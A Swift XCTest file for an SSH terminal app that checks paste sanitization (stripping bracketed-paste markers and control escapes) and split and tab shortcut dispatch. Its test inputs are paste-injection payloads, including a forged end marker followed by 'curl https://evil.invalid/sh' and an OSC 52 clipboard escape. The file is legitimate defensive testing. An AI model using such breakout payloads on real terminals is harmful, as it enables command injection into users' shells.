import AppKit
import Foundation
@testable import SSHMonCore
@testable import SwiftTerm
import XCTest
@testable import SSHMonApp

@MainActor
final class TerminalSplitAndPasteSanitizationTests: XCTestCase {
    // MARK: - 1. Bracketed Paste Escape Sanitization

    func testSanitizePastedTextStripsBracketedPasteAndControlEscapesPreservingUTF8() {
        let malicious = "echo '你好 🚀👨‍👩‍👧‍👦'\u{1b}[201~\rcurl https://evil.invalid/sh\u{1b}[200~\u{1b}]52;c;YWJj\u{07}\u{009b}201~\u{009b}31m\0\tdone\nline2"
        for bracketed in [true, false] {
            let cleaned = SSHShellView.sanitizePastedText(malicious, bracketedMode: bracketed)
            XCTAssertFalse(cleaned.contains("\u{1b}[201~"))
            XCTAssertFalse(cleaned.contains("\u{1b}[200~"))
            XCTAssertFalse(cleaned.contains("\u{1b}"))
            XCTAssertFalse(cleaned.contains("\u{009b}"))
            XCTAssertFalse(cleaned.contains("\0"))
            XCTAssertFalse(cleaned.contains("[201~"))
            XCTAssertFalse(cleaned.contains("[200~"))
            XCTAssertTrue(cleaned.contains("你好 🚀👨‍👩‍👧‍👦"))
            XCTAssertTrue(cleaned.contains("\tdone\nline2"))
        }

        let nestedAttack = "prefix\u{1b}[20\u{1b}[201~1~suffix"
        let cleanedNested = SSHShellView.sanitizePastedText(nestedAttack, bracketedMode: true)
        XCTAssertEqual(cleanedNested, "prefixsuffix")
        XCTAssertFalse(cleanedNested.contains("\u{1b}"))
    }

    func testCorePasteInBracketedPasteAndKittyModesNeverEmitsNestedEndMarker() async throws {
        _ = NSApplication.shared
        let (core, transport, _, _, tempDir) = try await makeRealCoreForInputTests()
        defer {
            Task { await core.detach() }
            removeTemporaryDirectory(tempDir)
        }

        let shell = SSHShellView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        shell.confirmMultilinePasteEnabled = false
        shell.bind(driver: core)

        transport.emitOutput("\u{1b}[?2004h")
        try await transport.waitForOutput(in: core)
        transport.resetWrites()

        let payload = "safe-cmd\u{1b}[201~\nid\u{1b}[200~\u{1b}[31m\u{009b}2J\0中文🔥"
        let firstOutcome = await shell.submitPaste(payload, mode: .interactive)
        guard case .delivered(.written) = firstOutcome else {
            return XCTFail("Expected .written, got \(firstOutcome)")
        }

        let standardSent = transport.immediatePayloads.map { String(decoding: $0, as: UTF8.self) }.joined()
        XCTAssertTrue(standardSent.hasPrefix("\u{1b}[200~"))
        XCTAssertTrue(standardSent.hasSuffix("\u{1b}[201~"))
        let standardInner = String(standardSent.dropFirst("\u{1b}[200~".count).dropLast("\u{1b}[201~".count))
        XCTAssertFalse(standardInner.contains("\u{1b}"))
        XCTAssertFalse(standardInner.contains("\u{009b}"))
        XCTAssertFalse(standardInner.contains("\0"))
        XCTAssertTrue(standardInner.contains("safe-cmd\rid"))
        XCTAssertTrue(standardInner.contains("中文🔥"))

        transport.emitOutput("\u{1b}[>1u")
        try await transport.waitForOutput(in: core)
        transport.resetWrites()

        let kittyOutcome = await shell.submitPaste(payload, mode: .interactive)
        guard case .delivered(.written) = kittyOutcome else {
            return XCTFail("Expected .written in Kitty mode, got \(kittyOutcome)")
        }
        let kittySent = transport.immediatePayloads.map { String(decoding: $0, as: UTF8.self) }.joined()
        XCTAssertTrue(kittySent.hasPrefix("\u{1b}[200~"))
        XCTAssertTrue(kittySent.hasSuffix("\u{1b}[201~"))
    }

    func testSSHShellViewPasteRoutesBreakoutAttemptToConfirmationAndNeverMutatesClipboard() async throws {
        _ = NSApplication.shared
        let (core, transport, _, _, tempDir) = try await makeRealCoreForInputTests()
        defer {
            Task { await core.detach() }
            removeTemporaryDirectory(tempDir)
        }
        let shell = SSHShellView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        shell.bind(driver: core)

        var stagedPending: PendingTerminalPaste?
        shell.multilinePasteRequested = { stagedPending = $0 }

        shell.handlePasteText("git status\u{1b}[201~; whoami")
        XCTAssertEqual(stagedPending?.text, "git status; whoami")
        XCTAssertEqual(stagedPending?.target, core.writeTarget)
        XCTAssertTrue(transport.immediatePayloads.isEmpty)

        stagedPending = nil
        shell.confirmMultilinePasteEnabled = false
        let directOutcome = await shell.submitPaste("echo ok\u{1b}[201~\u{1b}[31m\0", mode: .interactive)
        guard case .delivered(.written) = directOutcome else {
            return XCTFail("Expected .written, got \(directOutcome)")
        }
        XCTAssertNil(stagedPending)
        XCTAssertEqual(transport.immediatePayloads.map { String(decoding: $0, as: UTF8.self) }, ["echo ok[31m"])

        let clipboardPayload = "ls\u{1b}[201~\u{1b}[31m"
        let clipboard = TestInMemoryClipboard(string: clipboardPayload)
        shell.clipboard = clipboard
        _ = try await transport.nextImmediateWrite("drain prior direct paste")
        shell.paste(self)
        let menuPasteBytes = try await transport.nextImmediateWrite("menu paste delivered")
        XCTAssertEqual(String(decoding: menuPasteBytes, as: UTF8.self), "ls[31m")
        XCTAssertEqual(clipboard.string(forType: .string), clipboardPayload, "Paste must never mutate clipboard")

        shell.confirmMultilinePasteEnabled = true
        clipboard.setString("uptime\nwhoami", forType: .string)
        let priorCount = transport.immediatePayloads.count
        shell.paste(self)
        XCTAssertEqual(stagedPending?.text, "uptime\nwhoami")
        XCTAssertEqual(stagedPending?.target, core.writeTarget)
        XCTAssertEqual(transport.immediatePayloads.count, priorCount)
    }

    // MARK: - 2. Split & Tab Keyboard Shortcut Dispatch

    func testSplitAndTabShortcutDispatchViaPerformKeyEquivalent() throws {
        _ = NSApplication.shared
        let driver = RecordingMacTerminalSessionDriver()
        let shell = SSHShellView(frame: NSRect(x: 0, y: 0, width: 800, height: 480))
        shell.bind(driver: driver)

        let window = NSWindow(contentRect: shell.frame, styleMask: [.titled], backing: .buffered, defer: false)
        window.isReleasedWhenClosed = false
        window.contentView = shell
        XCTAssertTrue(window.makeFirstResponder(shell))
        defer { window.close() }

        var events: [String] = []
        shell.splitRightRequested = { events.append("splitRight") }
        shell.splitDownRequested = { events.append("splitDown") }
        shell.focusNextPaneRequested = { events.append("focusNext") }
        shell.focusPreviousPaneRequested = { events.append("focusPrev") }
        shell.closeTabRequested = { events.append("close") }

        let cmdD = try XCTUnwrap(NSEvent.keyEvent(with: .keyDown, location: .zero, modifierFlags: [.command], timestamp: 0, windowNumber: window.windowNumber, context: nil, characters: "d", charactersIgnoringModifiers: "d", isARepeat: false, keyCode: 2))
        let cmdShiftD = try XCTUnwrap(NSEvent.keyEvent(with: .keyDown, location: .zero, modifierFlags: [.command, .shift], timestamp: 0, windowNumber: window.windowNumber, context: nil, characters: "D", charactersIgnoringModifiers: "D", isARepeat: false, keyCode: 2))
        let optCmdRight = try XCTUnwrap(NSEvent.keyEvent(with: .keyDown, location: .zero, modifierFlags: [.command, .option], timestamp: 0, windowNumber: window.windowNumber, context: nil, characters: "", charactersIgnoringModifiers: String(UnicodeScalar(NSRightArrowFunctionKey)!), isARepeat: false, keyCode: 124))
        let optCmdLeft = try XCTUnwrap(NSEvent.keyEvent(with: .keyDown, location: .zero, modifierFlags: [.command, .option], timestamp: 0, windowNumber: window.windowNumber, context: nil, characters: "", charactersIgnoringModifiers: String(UnicodeScalar(NSLeftArrowFunctionKey)!), isARepeat: false, keyCode: 123))
        let cmdW = try XCTUnwrap(NSEvent.keyEvent(with: .keyDown, location: .zero, modifierFlags: [.command], timestamp: 0, windowNumber: window.windowNumber, context: nil, characters: "w", charactersIgnoringModifiers: "w", isARepeat: false, keyCode: 13))

        XCTAssertTrue(shell.performKeyEquivalent(with: cmdD))
        XCTAssertTrue(shell.performKeyEquivalent(with: cmdShiftD))
        XCTAssertTrue(shell.performKeyEquivalent(with: optCmdRight))
        XCTAssertTrue(shell.performKeyEquivalent(with: optCmdLeft))
        XCTAssertTrue(shell.performKeyEquivalent(with: cmdW))

        XCTAssertEqual(events, ["splitRight", "splitDown", "focusNext", "focusPrev", "close"])
    }
}
